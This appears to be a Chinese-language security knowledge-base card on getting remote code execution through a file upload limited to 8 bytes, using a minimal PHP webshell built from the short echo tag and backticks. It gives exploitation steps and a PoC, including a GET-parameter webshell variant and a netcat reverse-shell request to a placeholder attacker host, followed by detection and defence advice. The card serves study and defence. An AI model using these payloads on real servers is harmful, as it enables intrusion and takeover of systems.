---
id: web-php-rce-minimal-8byte-shorttag-backtick-webshell-upload-size-limit
title: 上传点限制文件 ≤8 字节但允许任意后缀：用 8 字节 <?=`ls`; 一句话 webshell（短 echo 标签 <?= 加反引号命令执行）拿 RCE
type: scenario
domain: web
path: web/php/rce
technique: minimal-8byte-php-shorttag-backtick-webshell
tags:
- php
- webshell
- file-upload
- short-tag
- backtick
- code-execution
- minimal-payload
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:39:43+08:00'
  notes: 已对照原文核对（任意后缀、<8bytes 限制与 8 字节实测上传成功、<?=`ls`; 与 /files/ 路径回显）；修正变体字节数 13→14；未实测
url: /docs/web/php/rce/web-php-rce-minimal-8byte-shorttag-backtick-webshell-upload-size-limit/
draft: false
kb_aliases:
- 8 字节 webshell
- <?=`ls`; 一句话
- 极短 PHP webshell
- 短 echo 标签 反引号
- 上传大小限制 webshell
- 最小 PHP 代码执行 payload
---

## 一句话结论

文件上传点允许任意后缀、但把文件大小压到极小（原文：必须小于 8 字节，新上传覆盖旧文件，落盘路径 `/files/<name>.php` 可直接访问）时，PHP 侧可用 **8 字节的 `<?=`ls`;`** 完成 RCE：`<?=` 是短 echo 标签（PHP 5.4+ 无条件可用，不受 `short_open_tag` 控制），`` `ls` `` 是反引号运算符（等价 `shell_exec`，把串当 shell 命令执行），再加 `;` 收尾——访问上传后的 `.php` 即执行命令并回显输出。

## 原理

- **`<?=` 短 echo 标签**：PHP 5.4 起 `<?=` 始终可用，等价 `<?php echo`，与 `short_open_tag` 指令无关。3 字节即可进入 PHP 代码并输出。
- **反引号运算符**：`` `cmd` `` 等价 `shell_exec('cmd')`，把内容当 shell 命令执行并返回标准输出；放在 `echo` 后即原样打印到 HTTP 响应。
- **组合**：`<?=`ls`;` ≡ `<?php echo `ls`; ?>`，整段 8 字节（`<` `?` `=` + `` ` `` `l` `s` `` ` `` + `;`）。原文构造写入 `x.php` 刚好 8 字节，上传成功并回显路径 `/files/x.php`；访问即执行 `ls`，输出目录内容。常规几十字节的 `<?php eval($_POST[..]);?>` 在 ≤8 字节预算下放不下，这个 8 字节 payload 是最小可用形态。
- **上传侧条件**：该上传点允许任意后缀（不校验扩展名）、不校验/不重编码内容、仅限制文件大小；文件落盘到 Web 可被 PHP 解析的目录并回显完整路径；每次新上传会覆盖上一次的文件（只能放一个最小 shell）。
- **边界**：`<?=` 需要 PHP ≥ 5.4（更早版本需开启 `short_open_tag`）；反引号/`shell_exec` 被加入 `disable_functions` 时失效；上传目录若禁用 PHP 执行（引擎关闭或非 PHP 处理器）也无法解析。

## 触发条件

- 上传功能允许任意后缀（至少允许 `.php`）且不检查文件内容，仅对文件大小限制极严（原文为 8 字节级别：称"必须小于 8 字节"，8 字节文件实测上传成功，具体阈值以目标为准）。
- 服务器 PHP ≥ 5.4，未禁用 `shell_exec`/反引号。
- 上传后的文件 URL 可访问、目录允许 PHP 解析执行；路径可预测或回显。

## 利用步骤

1. 探测上传点：允许后缀、大小阈值、是否覆盖、落盘路径是否回显（原文回显 `/files/<文件名>`）。
2. 在字节预算内构造 payload：`<?=` + 反引号 + 命令 + `` ` `` + `;`；原文用 `<?=`ls`;`（8 字节，无换行）。
3. 上传为 `xxx.php`，拿到访问路径。
4. 访问该文件执行命令、读取回显；若需要可重复执行任意命令，可将命令改为读请求参数：`<?=`$_GET[x]`;`（14 字节，反引号内会插值 `$_GET[x]`）——仅在大小预算允许时使用。
5. 用得到的命令执行能力继续（如反弹 shell）。

## PoC

```text
# 上传文件内容（8 字节，无换行）:
<?=`ls`;

# 访问:
GET /files/<name>.php HTTP/1.1
Host: <target>
# 响应即 ls 的输出

# 预算允许时的可交互变体（14 字节）:
<?=`$_GET[x]`;
# 请求 ?x=nc%20-e%20/bin/bash%20<attacker>%204444
```

## 变体与关联

- 关联：[[web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput]]（短标签配合 WAF 内容绕过上传 webshell）、[[web-generic-file-upload-php-shorttag-assert-foreach-content-waf-bypass]]、[[web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload]]（短标签 + 反引号在受限 eval 环境下的用法）。
- 变体：字节预算更宽时可选 `<?=`$_GET[0]`;`（14 字节）或 `<?php \`$_GET[0]\`;`；执行单条短命令用 `id`/`ls`/`cat /f*` 等最短串；需要空格而字节受限时用 `$IFS`/通配符。
- 变体：若上传点有限制后缀白名单，需另配合解析漏洞/后缀绕过（见文件上传类卡），本卡只解决"体积被压到最小"这一环。
- 边界：PHP < 5.4 且未开 `short_open_tag` 时 `<?=` 不可用（只能退而用 `<?` 长 2 字节的短标签或更长写法）；`disable_functions` 禁 `shell_exec`（反引号同属 shell_exec）后本 payload 失效；上传目录禁 PHP 解析则不成立。

## 检测与防御

- 检测：上传文件内容为极短 PHP（含 `<?=`、反引号）、上传目录出现 `.php` 并被随即请求；Web 进程派生 `sh -c` 子进程（`echo`/`ls` 等短命令）。
- 防御：按真实扩展名/内容拒绝 PHP 上传；上传目录禁用脚本解析（`php_admin_flag engine off` 或移除 PHP 处理器）；`disable_functions` 禁用 `shell_exec` 等危险函数（反引号同样受限）；Web 进程最小权限与只读目录；对上传文件设置最小长度/内容校验，并做 RASP 与文件监控。
